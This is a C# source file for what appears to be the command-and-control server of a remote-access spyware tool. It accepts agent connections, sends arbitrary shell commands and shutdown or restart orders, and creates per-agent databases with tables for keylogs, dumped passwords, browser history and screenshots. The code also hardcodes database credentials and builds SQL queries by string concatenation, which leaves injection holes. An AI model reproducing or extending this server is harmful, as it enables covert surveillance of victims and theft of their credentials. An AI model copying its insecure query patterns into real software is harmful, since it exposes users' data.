using Crypto;
using Google.Protobuf;
using Network;
using Npgsql;
using Npgsql.PostgresTypes;
using Npgsql.Replication.PgOutput.Messages;
using System.ComponentModel.Design;
using System.Data;
using System.Diagnostics.CodeAnalysis;
using System.Globalization;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection.Metadata;
using System.Reflection.PortableExecutable;
using System.Runtime.Serialization.Json;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using UsingProtobuf;
using static System.Runtime.InteropServices.JavaScript.JSType;

public static class ManagementDatabaseUsage {

    public static PostgresUsage SetupConnection()
    {
        try
        {
            return new PostgresUsage("Host=localhost;Username=postgres;Password=postgres;Database=management");
        }
        catch (Exception ex)
        {
            Console.WriteLine(ex.ToString());
            return null;
        }
    }

    public static void SetupConnection(PostgresUsage postgres)
    {
        try
        {
            postgres = new PostgresUsage("Host=localhost;Username=postgres;Password=postgres;Database=management");
        }
        catch (Exception ex)
        {
            Console.WriteLine(ex.ToString());
        }
    }
    public static void CreateNewUser(PostgresUsage postgres, string username, string password)
    {
        try
        {
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.Parameters.Clear();
            cmd.CommandText = "INSERT INTO login(username, password) VALUES(@username, @password);";
            cmd.Parameters.AddWithValue("username", username);
            cmd.Parameters.AddWithValue("password", password);
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine("There's a problem in user creation :\n" + ex.ToString());
        }
    }
    public static void DeleteUser(PostgresUsage postgres, string username)
    {
        Console.WriteLine("Deleting user: " + username);
        try
        {
            string client_id = GetClientIDByUsername(postgres, username);
            var reader = postgres.GetOutputFromExecution("SELECT computer_id FROM connected_computer WHERE client_id = '" + client_id + "';");
            List<string> DatabaseNames = new List<string>();
            if (reader.HasRows)
            {
                DatabaseNames.Add(reader.GetValue(0).ToString());
                while (reader.Read())
                {
                    DatabaseNames.Add(reader.GetValue(0).ToString());
                }
            }
            reader.Close();

            foreach (string dbName in DatabaseNames)
            {
                Console.WriteLine("deleting Agent Database: d" + dbName);
                postgres.ExecuteWithOutOutput("DROP DATABASE IF EXISTS d" + dbName + ";");
            }
            postgres.ExecuteWithOutOutput("DELETE FROM connected_computer WHERE client_id = (SELECT client_id FROM login WHERE username = '" + username + "');");
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.Parameters.Clear();
            cmd.CommandText = "DELETE FROM login WHERE username = @username;";
            cmd.Parameters.AddWithValue("username", username);
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine("There's a problem in user deletion :\n" + ex.ToString());
        }
    }

    public static string GetClientIDByUsername(PostgresUsage postgres, string userName) {
        var reader = postgres.GetOutputFromExecution("SELECT client_id FROM login WHERE username = '" + userName + "';");
        string res = reader.GetValue(0).ToString();
        Console.WriteLine("Client ID for user " + userName + " is: " + res);
        reader.Close();
        return res;
    }

    public static void ConnectClientwithComputer(PostgresUsage postgres, string userName, string computerID) {
        string clientID = GetClientIDByUsername(postgres, userName);
        postgres.ExecuteWithOutOutput("INSERT INTO connected_computer(client_id, computer_id) VALUES('" + clientID + "', '" + computerID + "');");
    }
}

public static class AgentDatabaseUsage {
    public static void ClearCommandOutputLog(PostgresUsage postgres) {
        try
        {
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.CommandText = "TRUNCATE TABLE command_output_log";
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine("Theres a error in clearing command output log : " + ex.Message);
        }
    }
    public static void InsertCommandOutputToLog(PostgresUsage postgres, int id, string commandOutput) {
        try
        {
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.Parameters.Clear();
            cmd.CommandText = "UPDATE command_output_log SET output = @output WHERE id = @id";
            cmd.Parameters.AddWithValue("id", id);
            cmd.Parameters.AddWithValue("output", commandOutput);
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine("Theres a error in adding command output to table : " + ex.Message);
        }
    }
    public static void InsertCommandToLog(PostgresUsage postgres, int id, string command)
    {
        try
        {
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.Parameters.Clear();
            cmd.CommandText = "INSERT INTO command_output_log(id,command) VALUES(@id,@command)";
            cmd.Parameters.AddWithValue("id", id);
            cmd.Parameters.AddWithValue("command", command);
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine($"Parameters: id {id}, command, {command}");
            Console.WriteLine("Theres a error in adding command to table : " + ex.Message);
        }
    }

    public static string GetLastRule(PostgresUsage postgres) {
        string rules = "";
        try
        {
            var reader = postgres.GetOutputFromExecution("SELECT rules FROM rules ORDER BY received_time DESC LIMIT 1;");
            if (reader.HasRows)
            {
                rules = reader.GetValue(0).ToString();
            }
            else
            {
                Console.WriteLine("No rules found.");
            }
            reader.Close();
        }
        catch (Exception ex)
        {
            Console.WriteLine("There's a problem in rules reading :\n" + ex.ToString());
        }
        return rules;
    }

    public static void DeleteMessage(PostgresUsage postgres, string message)
    {
        Console.WriteLine("Deleting message: " + message);
        try
        {
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.Parameters.Clear();
            cmd.CommandText = "DELETE FROM messages WHERE message = @msg;";
            cmd.Parameters.AddWithValue("msg", message);
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine("There's a problem in message deletion :\n" + ex.ToString());
        }
    }
    public static void InsertMessage(PostgresUsage postgres, string message)
    {
        try
        {
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.Parameters.Clear();
            cmd.CommandText = "INSERT INTO messages(message) VALUES(@msg)";
            cmd.Parameters.AddWithValue("msg", message);
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine("There's a problem in message insertion :\n" + ex.ToString());
        }
    }

    public static void InsertMessage(PostgresUsage postgres, string condition, string message)
    {
        try
        {
            NpgsqlCommand cmd = postgres.GetCmdObject();
            cmd.Parameters.Clear();
            cmd.CommandText = "INSERT INTO messages(condition,message) VALUES(@conditon,@msg)";
            cmd.Parameters.AddWithValue("msg", message);
            cmd.Parameters.AddWithValue("conditon", condition);
            cmd.ExecuteNonQuery();
        }
        catch (Exception ex)
        {
            Console.WriteLine("There's a problem in message insertion :\n" + ex.ToString());
        }
    }

    public static void PrintAllMessages(PostgresUsage postgres) {
        try
        {
            var reader = postgres.GetOutputFromExecution("SELECT message FROM messages;");
            if (reader.HasRows)
            {
                Console.WriteLine(reader.GetValue(0));
                while (reader.Read())
                {
                    Console.WriteLine(reader.GetValue(0));
                }
            }else
            {
                Console.WriteLine("No messages found.");
            }
            reader.Close();
        }
        catch(Exception ex) { 
            Console.WriteLine("There's a problem in message reading :\n" + ex.ToString());
        }
    }

    private static void CreateAgentDatabase(PostgresUsage postgres)
    {
        Console.WriteLine("Creating tables for new Agent Database...");
        postgres.ExecuteWithOutOutput("CREATE TABLE messages (" +
                                      "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                      "condition VARCHAR(50)," +
                                      "received_time timestamp default current_timestamp," +
                                      "message TEXT NOT NULL" +
                                      ");");
        postgres.ExecuteWithOutOutput("CREATE TABLE history_dump (" +
                                      "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                      "condition VARCHAR(50)," +
                                      "site VARCHAR(50) NOT NULL," +
                                      "browser VARCHAR(20) NOT NULL," +
                                      "profile VARCHAR(30) NOT NULL," +
                                      "visit_time timestamp" +
                                      ");");
        postgres.ExecuteWithOutOutput("CREATE TABLE screenshots (" +
                                      "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                      "condition VARCHAR(50)," +
                                      "received_time timestamp default current_timestamp," +
                                      "file BYTEA NOT NULL" +
                                      ");");
        postgres.ExecuteWithOutOutput("CREATE TABLE rules (" +
                                      "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                      "rules TEXT NOT NULL," +
                                      "received_time timestamp default current_timestamp" +
                                      ");");
        postgres.ExecuteWithOutOutput("CREATE TABLE keylog (" +
                                      "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                      "condition VARCHAR(50)," +
                                      "received_time timestamp default current_timestamp," +
                                      "key_interval TEXT NOT NULL" +
                                      ");");
        postgres.ExecuteWithOutOutput("CREATE TABLE password_dump (" +
                                      "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                      "site VARCHAR(50) NOT NULL," +
                                      "username VARCHAR(30) NOT NULL," +
                                      "password VARCHAR(30) NOT NULL" +
                                      ");");
        postgres.ExecuteWithOutOutput("CREATE TABLE system_info (" +
                                      "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                      "process_name VARCHAR(40) NOT NULL," +
                                      "working_time timestamp NOT NULL," +
                                      "hostname VARCHAR(40)" +
                                      ");");
        postgres.ExecuteWithOutOutput("CREATE TABLE command_output_log (" +
                                      "id BIGSERIAL NOT NULL UNIQUE," +
                                      "command TEXT NOT NULL," +
                                      "output TEXT" +
                                      ");");
    }
    public static PostgresUsage SetupConnection(string database)
    {
        try
        {
            PostgresUsage postgres = new PostgresUsage($"Host=localhost;Username=postgres;Password=postgres;Database=d{database}");
            return postgres;
        }
        catch (Exception ex)
        {
            if (ex.HResult == -2147467259) {
                Console.WriteLine("No data base Exist");
                Console.WriteLine("Trying to create new Database for that Agent");
                PostgresUsage postgres = null;
                try
                {
                    postgres = ManagementDatabaseUsage.SetupConnection();
                    postgres.ExecuteWithOutOutput($"CREATE DATABASE d{database};");
                    postgres.CloseAll();
                    postgres.Reconnect($"Host=localhost;Username=postgres;Password=postgres;Database=d{database}");

                }
                catch(Exception exFatal)
                {
                    if (ex.HResult == -2147467259)
                    {
                        Console.WriteLine("Fatal error, There's no management database");
                        postgres.CloseAll();
                        return null;
                    }
                    else { 
                        Console.WriteLine(exFatal.ToString());
                        postgres.CloseAll();
                        return null;
                    }
                }
                if (postgres != null) {
                    try
                    {
                        CreateAgentDatabase(postgres);
                        return postgres;
                    }
                    catch(Exception exFatal) {
                        Console.WriteLine(exFatal);
                        postgres.CloseAll();
                        return null;
                    }
                }
            }
        }
        return null;
    }
}
public class PostgresUsage {
    private NpgsqlConnection conn;
    private NpgsqlCommand cmd = new NpgsqlCommand();
    private NpgsqlDataReader dataReader;
    public PostgresUsage(string connStr)
    {
        conn = new NpgsqlConnection(connStr);
        SetupCmdAndOpenConn();
    }

    public PostgresUsage(NpgsqlConnection conn)
    {
        this.conn = conn;
        SetupCmdAndOpenConn();
    }

    public void Reconnect(string connStr) {
        conn = new NpgsqlConnection(connStr);
        SetupCmdAndOpenConn();
    }

    private void SetupCmdAndOpenConn() {
        conn.Open();
        cmd.CommandType = CommandType.Text;
        cmd.Connection = conn;
    }
    public NpgsqlCommand GetCmdObject() {
        return cmd;
    }
    public NpgsqlDataReader GetOutputFromExecution(string SQLCommand)
    {
        cmd.CommandText = SQLCommand;
        dataReader = cmd.ExecuteReader();
        dataReader.Read();
        return dataReader;
    }
    public void ExecuteWithOutOutput(string SQLCommand)
    {
        cmd.CommandText = SQLCommand;
        cmd.ExecuteNonQuery();
    }
    public void CloseAll() {
        if (dataReader != null)
        {
            dataReader.Close();
        }
        conn.Close();
    }
}

internal class Program
{
    public static void CommandAndReceiveMessagesFromAgent(PostgresUsage postgres, Net net) { 
        Thread receiveMessagesThread = new Thread(() => ProcessMessages(postgres, net));
        receiveMessagesThread.IsBackground = true;
        receiveMessagesThread.Start();
        int i = 1;
        while (true)
        {
            Console.Write("Enter Command to send to Agent: ");
            string command = Console.ReadLine();
            try
            {
                string[] split = command.Split(Protocol.Delimiters.Field);
                if (split.Length > 2)
                {
                    Console.WriteLine("Invalid command format. Use: <Type>:<Command> Example: cmd:whoami");
                }
                else
                {
                    switch (split[0])
                    {
                        case "cmd":
                            AgentDatabaseUsage.InsertCommandToLog(postgres, i, command);
                            net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.ObeyToServer + Protocol.Delimiters.Interrupt + i + Protocol.Delimiters.Interrupt + split[1]);
                            break;
                        case "Power":
                            switch (split[1])
                            {
                                case Protocol.FunctionalMessages.HandleInterrupt.Interrupts.PowerCommands.Shutdown:
                                    AgentDatabaseUsage.InsertCommandToLog(postgres, i, command);
                                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.Power + Protocol.Delimiters.Interrupt + i + Protocol.Delimiters.Interrupt + Protocol.FunctionalMessages.HandleInterrupt.Interrupts.PowerCommands.Shutdown);
                                    break;
                            }
                            break;
                        case "Agent":
                            switch (split[1])
                            {
                                case "Restart":
                                    AgentDatabaseUsage.InsertCommandToLog(postgres, i, command);
                                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.PowerCommands.Restart + Protocol.Delimiters.Interrupt + i + Protocol.Delimiters.Interrupt + split[1]);
                                    break;
                                default:
                                    Console.WriteLine("Unknown Agent command. Use 'Restart'.");
                                    break;
                            }
                            break;


                        default:
                            Console.WriteLine("Unknown command type. Use 'cmd' or 'Power'.");
                            break;
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("Error sending command: " + ex.ToString());
            }
        }
    }

    public static void ProcessMessages(PostgresUsage postgres, Net net)
    {
        while (true)
        {
            try
            {
                string MSG = net.ReceiveDecryptedMessageToString();
                string[] split = MSG.Split(Protocol.Delimiters.Field);
                Console.WriteLine("Type: " + split[0] + " Size: " + split[1] + " ID/ProtobufType: " + split[2]);
                if (split[0] == Protocol.MessageTypes.Command)
                {
                    Console.WriteLine("Received Command Output");

                    HandleCommandOutput(postgres, net, int.Parse(split[1]), split[2]);
                }
                else if (split[0] == Protocol.MessageTypes.Protobuf)
                {
                    Console.WriteLine("Received Protobuf");
                    HandleProtobufMessage(postgres, net, int.Parse(split[1]), split[2]);

                }
                else
                {
                    Console.WriteLine("Unknown message type received: " + MSG);
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("Theres an error in receving message: " + ex.ToString());
            }
        }
    }
    public static void HandleCommandOutput(PostgresUsage postgres, Net net, int size, string id ,int count = 3)
    {
        try
        {
            Console.WriteLine($"Size: {size}");

            int totalDecrypted = 0;
            List<string> buffer = new List<string>();

            // Process chunks
            while (totalDecrypted < size)
            {
                string data = net.ReceiveDecryptedMessageToString(Protocol.Settings.NetworkSettings.MaxChunkSize);
                if (data == null || data.Length == 0)
                    break;

                buffer.AddRange(data);
                totalDecrypted += data.Length;

                if (totalDecrypted >= size)
                    break;
            }
            if (totalDecrypted != size)
            {
                if (count != 0)
                {
                    Console.WriteLine("GOT INVALID MESSAGE");
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.MessageInvalid + Protocol.Delimiters.Interrupt + id);
                    HandleCommandOutput(postgres, net, size, id, count - 1);
                }
                else { 
                    return;
                }
            }
            else
            {
                
                net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.MessageValid + Protocol.Delimiters.Interrupt + id);
                Console.WriteLine("Total Decrypted: " + totalDecrypted);
                string[] outputb = buffer.ToArray();
                string output = "";
                Console.WriteLine($"Final decrypted size: {outputb.Length} bytes");
                Console.WriteLine("The Output is:");
                foreach (string outputString in outputb)
                {
                    Console.Write(output);
                    output += outputString;
                }
                AgentDatabaseUsage.InsertCommandOutputToLog(postgres, int.Parse(id), output);
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"ProtoBuf handler error: {ex.Message}");
        }
        // Placeholder for command output handling logic
        Console.WriteLine("Handling command output...");
    }
    public static void HandleProtobufMessage(PostgresUsage postgres, Net net, int size, string protobufType)
    {
        try
        {
            Console.WriteLine($"Size: {size}");

            int totalDecrypted = 0;
            List<byte> buffer = new List<byte>();

            // Process chunks
            while (totalDecrypted < size)
            {
                    byte[] data = net.ReceiveDecryptedMessageToBytes(Protocol.Settings.NetworkSettings.MaxChunkSize);
                    if (data == null || data.Length == 0)
                        break;

                    buffer.AddRange(data);
                    totalDecrypted += data.Length;
                
                // Process all complete chunks in buffer
                

                if (totalDecrypted >= size)
                    break;
            }

            byte[] outputb = buffer.ToArray();
            Console.WriteLine($"Final decrypted size: {outputb.Length} bytes");

            // Process based on type
            ProcessProtoBufMessage(postgres,protobufType, outputb);
        }
        catch (Exception ex)
        {
            Console.WriteLine($"ProtoBuf handler error: {ex.Message}");
        }
    }
    public static void ProcessProtoBufMessage(PostgresUsage postgres, string protobufType, byte[] data)
    {
        switch (protobufType) {
            case "SimpleStringOutput":
                UsingProtobuf.SimpleStringOutputt message = new UsingProtobuf.SimpleStringOutputt(data);
                Console.WriteLine("Condition: " + message.GetCondition());
                Console.WriteLine("Output: " + message.GetOutput());
                AgentDatabaseUsage.InsertMessage(postgres, message.GetCondition(), message.GetOutput());
                break;
                default:
                Console.WriteLine("Unknown Protobuf type: " + protobufType);
                break;
        }
    }
    private static void Main(string[] args)
    {
        string NewstVersion = "V1.1";


        Console.WriteLine("Starting Server...");
        Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        socket.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
        socket.Bind(new IPEndPoint(0, Protocol.Settings.NetworkSettings.DefaultServerPort));
        socket.Listen(0);
        Socket sock = socket.Accept();



        Net net = new Net(sock, ClientRSA.ManageAndGetSymmetricKeyExchange(sock));
        
        string MSG = net.ReceiveDecryptedMessageToString();
        Console.WriteLine("Received Message: " + MSG);
        string ClientVersion = MSG.Split("is ")[1];
        Console.WriteLine("Client Version is: " + ClientVersion);

        if (ClientVersion == NewstVersion)
        {
            net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.None);
            Console.WriteLine("Client is up to date.");
            MSG = net.ReceiveDecryptedMessageToString();
            if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.Test) {
                net.SendEncryptedStringToServer("whoami");
                MSG = net.ReceiveDecryptedMessageToString();
                if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.Fail)
                {
                    Console.WriteLine("Client failed whoami command.");
                    return;
                }
                Console.WriteLine("Received whoami output: " + MSG);
                MSG = net.ReceiveDecryptedMessageToString();
                if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.WaitToConfirm)
                {
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ServerConfirm);
                    MSG = net.ReceiveDecryptedMessageToString();
                    Console.WriteLine(MSG);
                    if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ReadyForCommand)
                    {
                        Console.WriteLine("Client is ready for commands.");
                        MSG = net.ReceiveDecryptedMessageToString();
                        if (MSG == Protocol.FunctionalMessages.RuleProcess.AskRules)
                        {
                            Console.WriteLine("Client is asking for rules.");

                            net.SendEncryptedStringToServer(Protocol.FunctionalMessages.RuleProcess.YesAnswer);
                            PostgresUsage postgres = AgentDatabaseUsage.SetupConnection("wdad1");
                            net.SendEncryptedStringToServer(AgentDatabaseUsage.GetLastRule(postgres));
                            AgentDatabaseUsage.ClearCommandOutputLog(postgres);
                            CommandAndReceiveMessagesFromAgent(postgres, net);
                        }
                    }
                    else
                    {
                        Console.WriteLine("Client failed to be ready for commands.");
                        //return;
                    }
                }
                else {
                    Console.WriteLine("OTHER MESSAGE: " + MSG);
                }
            }

        }
        else 
        {
        
        }

        Console.ReadLine();

        //PostgresUsage postgres = ManagementDatabaseUsage.SetupConnection();
        //if (postgres != null)
        //{
        //    UsingProtobuf.SimpleStringOutputt testing = new SimpleStringOutputt("condition", "action", "this is a test");
        //    Console.WriteLine("The Output -> " + testing.GetOutput());
        //    Console.WriteLine("converting to byte array");
        //    byte[] byteArray = testing.ToByteArray();
        //    Console.WriteLine("Byte array length: " + byteArray.Length);

        //    SimpleStringOutputt simpleString = new SimpleStringOutputt(byteArray);

        //    Console.WriteLine("The Output from byte array -> " + simpleString.GetOutput());

        //    //Console.WriteLine("Username: ");
        //    //string username = Console.ReadLine();
        //    //Console.WriteLine("Password: ");
        //    //string password = Console.ReadLine();
        //    //ManagementDatabaseUsage.CreateNewUser(postgres, username, password);
        //    //string computerID = Console.ReadLine().ToLower();
        //    //ManagementDatabaseUsage.ConnectClientwithComputer(postgres, username, computerID);

        //    //postgres = AgentDatabaseUsage.SetupConnection(computerID);
        //    //Console.WriteLine("What Message you want to add:");
        //    //string msg = Console.ReadLine();
        //    //AgentDatabaseUsage.InsertMessage(postgres, msg);
        //    //AgentDatabaseUsage.PrintAllMessages(postgres);
        //    //Console.WriteLine("Deleting the message you just added...");
        //    //AgentDatabaseUsage.DeleteMessage(postgres, msg);
        //    //AgentDatabaseUsage.PrintAllMessages(postgres);
        //}
    }
}